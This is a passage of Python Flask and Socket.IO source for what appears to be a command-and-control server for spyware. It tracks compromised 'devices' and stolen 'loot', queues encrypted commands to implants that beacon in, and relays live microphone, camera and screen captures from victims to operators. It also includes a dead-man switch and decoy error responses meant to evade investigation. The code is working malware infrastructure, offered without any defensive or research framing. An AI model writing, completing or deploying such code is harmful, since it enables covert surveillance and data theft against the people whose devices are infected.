        pending_decrypts = DecryptJob.query.filter_by(
            status="pending").count()
        audit(op.username, "operator", "dashboard", "success")
        db.session.commit()
        return jsonify({
            "region": Config.REGION,
            "devices": {"total": devices_total, "active": devices_active,
                        "online": devices_online},
            "loot": {"count": loot_total, "bytes": int(loot_bytes or 0)},
            "commands": {"queued": queued, "inflight": inflight},
            "chunks": {"open": chunk_open},
            "decrypts": {"pending": pending_decrypts},
            "server_time": now.isoformat(),
        }), 200

    @app.route(ROUTES["deadman"], methods=["POST"])
    @limiter.limit("30/minute")
    @require_operator("admin")
    def deadman():
        op = g.operator
        if not request.is_json:
            return jsonify({"err": "unsupported_media_type"}), 415
        data = request.get_json(silent=True) or {}
        action = as_str(data.get("action"), 16)

        if action == "heartbeat":
            raw_shares = as_list_of_str(data.get("shares"), 16, 512)
            if raw_shares is None:
                return jsonify({"err": "invalid_shares"}), 400
            ok, reason = deadman_heartbeat(raw_shares)
            if not ok:
                audit(op.username, "operator", "deadman", "failure",
                      detail=reason)
                db.session.commit()
                return jsonify({"err": reason}), 403
            audit(op.username, "operator", "deadman", "success",
                  detail="heartbeat")
            db.session.commit()
            return jsonify({"status": "armed"}), 200

        if action == "disarm":
            st = DeadmanState.query.first()
            if st:
                st.armed = False
            audit(op.username, "operator", "deadman", "success",
                  detail="disarm")
            db.session.commit()
            return jsonify({"status": "disarmed"}), 200

        return jsonify({"err": "invalid_action"}), 400

    @app.route(ROUTES["audit_anchor"], methods=["POST"])
    @limiter.limit("10/minute")
    @require_operator("admin")
    def audit_anchor():
        op = g.operator
        result = anchor_root()
        audit(op.username, "operator", "audit_anchor", "success",
              detail=json.dumps(result)[:512])
        db.session.commit()
        return jsonify(result), 200

    @app.route(ROUTES["audit_verify"], methods=["GET"])
    @limiter.limit("30/minute")
    @require_operator("admin")
    def audit_verify():
        op = g.operator
        anchor_id = as_int(request.args.get("anchor_id"), 1, 2**31 - 1)
        if anchor_id is None:
            return jsonify({"err": "invalid_anchor_id"}), 400
        ok = verify_anchor(anchor_id)
        audit(op.username, "operator", "audit_verify",
              "success" if ok else "failure", target=str(anchor_id))
        db.session.commit()
        return jsonify({"anchor_id": anchor_id, "valid": ok}), 200


def _maybe_pad(payload_b64: str) -> str:
    try:
        raw = base64.b64decode(payload_b64)
    except Exception:
        return payload_b64
    padded = pad_payload(raw, Config.PAD_ALIGNMENT)
    return base64.b64encode(padded).decode()


def _encrypt_command_for_device(device, dek, cmd_text, delivery_id,
                                command_id, seq):
    """Use Double Ratchet if state exists, else v2."""
    try:
        from ratchet_service import has_ratchet_state, encrypt_for_device
        if has_ratchet_state(device):
            return encrypt_for_device(
                device, dek, cmd_text.encode(),
                aad=f"{device.id}|cmd|{delivery_id}:{command_id}".encode(),
            )
    except Exception as e:
        logger.warning("ratchet encrypt fallback: %s", e)
    return encrypt_command(dek, device.id, cmd_text, delivery_id,
                           command_id, seq)


def _register_ws(app: Flask) -> None:
    from flask_socketio import emit, disconnect
    import time as _time

    @socketio.on("connect")
    def _ws_connect(auth):
        if not isinstance(auth, dict):
            disconnect()
            return False
        device_id = as_str(auth.get("device_id"), 64)
        psk = as_str(auth.get("psk"), 256)
        ts = as_str(auth.get("timestamp"), 32)
        counter = as_int(auth.get("counter"), 0, 2**63 - 1)
        signature = as_str(auth.get("signature"), 256)
        versions = as_list_of_int(auth.get("protocol_versions"), 8, 0, 1000)

        if not all([device_id, psk, ts, signature]) \
                or counter is None or versions is None:
            disconnect()
            return False

        from crypto_layer import sign_request
        import hmac as _hmac
        from werkzeug.security import check_password_hash

        device = db.session.get(Device, device_id)
        if device is None or device.status != "active":
            disconnect()
            return False
        if not check_password_hash(device.psk_hash, psk):
            disconnect()
            return False

        try:
            ts_i = int(ts)
        except ValueError:
            disconnect()
            return False
        if abs(_time.time() - ts_i) > Config.REPLAY_WINDOW_SECONDS:
            disconnect()
            return False

        expected = sign_request(psk, device_id, "WS", "/ws",
                                ts, str(counter), b"")
        if not _hmac.compare_digest(expected, signature):
            disconnect()
            return False

        from sqlalchemy import update as _update
        res = db.session.execute(
            _update(Device)
            .where(Device.id == device_id, Device.last_counter < counter)
            .values(last_counter=counter, last_seen=datetime.utcnow())
        )
        if res.rowcount != 1:
            db.session.rollback()
            disconnect()
            return False

        negotiated = negotiate_protocol(versions)
        if negotiated is None:
            db.session.rollback()
            disconnect()
            return False
        device.protocol_version = negotiated
        db.session.commit()

        g.ws_device_id = device_id
        g.ws_msg_times = []
        g.ws_request_id = str(uuid.uuid4())
        emit("ready", {
            "protocol_version": negotiated,
            "beacon_interval": compute_beacon_interval(device),
        })

    def _ws_rate_ok() -> bool:
        now = _time.time()
        times = getattr(g, "ws_msg_times", [])
        times = [t for t in times if now - t < 60]
        if len(times) >= Config.WS_MSG_PER_MINUTE:
            return False
        times.append(now)
        g.ws_msg_times = times
        return True

    @socketio.on("poll")
    def _ws_poll(_data):
        if not _ws_rate_ok():
            disconnect()
            return
        device_id = getattr(g, "ws_device_id", None)
        if device_id is None:
            disconnect()
            return
        if deadman_check():
            emit("gone", {})
            disconnect()
            return
        try:
            device = lock_device_for_update(device_id)
            if device is None or device.status != "active":
                disconnect()
                return
            now = datetime.utcnow()
            device.last_seen = now
            dek = _device_dek(device)
            queued = (
                CommandQueue.query.filter_by(
                    device_id=device.id, status="queued")
                .order_by(CommandQueue.created_at.asc())
                .with_for_update().first()
            )
            if queued is not None:
                delivery_id = str(uuid.uuid4())
                seq = device.ratchet_srv2dev
                device.ratchet_srv2dev = seq + 1
                queued.status = "delivered"
                queued.delivery_id = delivery_id
                queued.delivered_at = now
                queued.ratchet_seq = seq
                queued.expires_at = now + timedelta(
                    seconds=Config.DELIVERY_TIMEOUT_SECONDS)
                cmd_text = queued.command
                command_id = queued.command_id
            else:
                delivery_id = str(uuid.uuid4())
                command_id = str(uuid.uuid4())
                seq = device.ratchet_srv2dev
                device.ratchet_srv2dev = seq + 1
                cmd_text = "SLEEP"
            payload = _encrypt_command_for_device(
                device, dek, cmd_text, delivery_id, command_id, seq)
            db.session.commit()
            emit("command", {"cmd": _maybe_pad(payload),
                             "delivery_id": delivery_id,
                             "command_id": command_id,
                             "ratchet_seq": seq})
        except SQLAlchemyError:
            db.session.rollback()
            disconnect()

    @socketio.on("join_device_room")
    def _ws_join_room(data):
        try:
            device_id = (data or {}).get("device_id", "")
            if not device_id:
                return
            from flask_socketio import join_room
            join_room(f"op:{device_id}")
        except Exception:
            pass

    @socketio.on("mic_frame")
    def _ws_mic_frame(data):
        try:
            did = (data or {}).get("device_id") if isinstance(data, dict) else None
            if did:
                socketio.emit("mic_frame", data, room=f"op:{did}")
        except Exception:
            pass

    @socketio.on("cam_frame")
    def _ws_cam_frame(data):
        try:
            did = (data or {}).get("device_id") if isinstance(data, dict) else None
            if did:
                socketio.emit("cam_frame", data, room=f"op:{did}")
        except Exception:
            pass

    @socketio.on("screen_frame")
    def _ws_screen_frame(data):
        try:
            did = (data or {}).get("device_id") if isinstance(data, dict) else None
            if did:
                socketio.emit("screen_frame", data, room=f"op:{did}")
        except Exception:
            pass

    @socketio.on("disconnect")
    def _ws_disconnect():
        pass


def _register_errors(app: Flask) -> None:

    @app.errorhandler(HTTPException)
    def _http(e: HTTPException):
        d = decoy_or_none(request.path)
        if d is not None:
            return d
        return jsonify({"err": e.name.lower().replace(" ", "_")}), e.code

    @app.errorhandler(SQLAlchemyError)
    def _db(_e):
        db.session.rollback()
        logger.exception("database error")
        return jsonify({"err": "internal_error"}), 500

    @app.errorhandler(Exception)
    def _any(e):
        logger.exception("unhandled: %s", type(e).__name__)
        return jsonify({"err": "internal_error"}), 500


app = create_app()

if __name__ == "__main__":
    port = int(os.environ.get("FLASK_RUN_PORT", 5000))
    host = os.environ.get("FLASK_RUN_HOST", "0.0.0.0")
    logger.warning("Development server on %s:%s; do not expose publicly",
                   host, port)
    socketio.run(app, host=host, port=port, debug=False,
                 allow_unsafe_werkzeug=True)
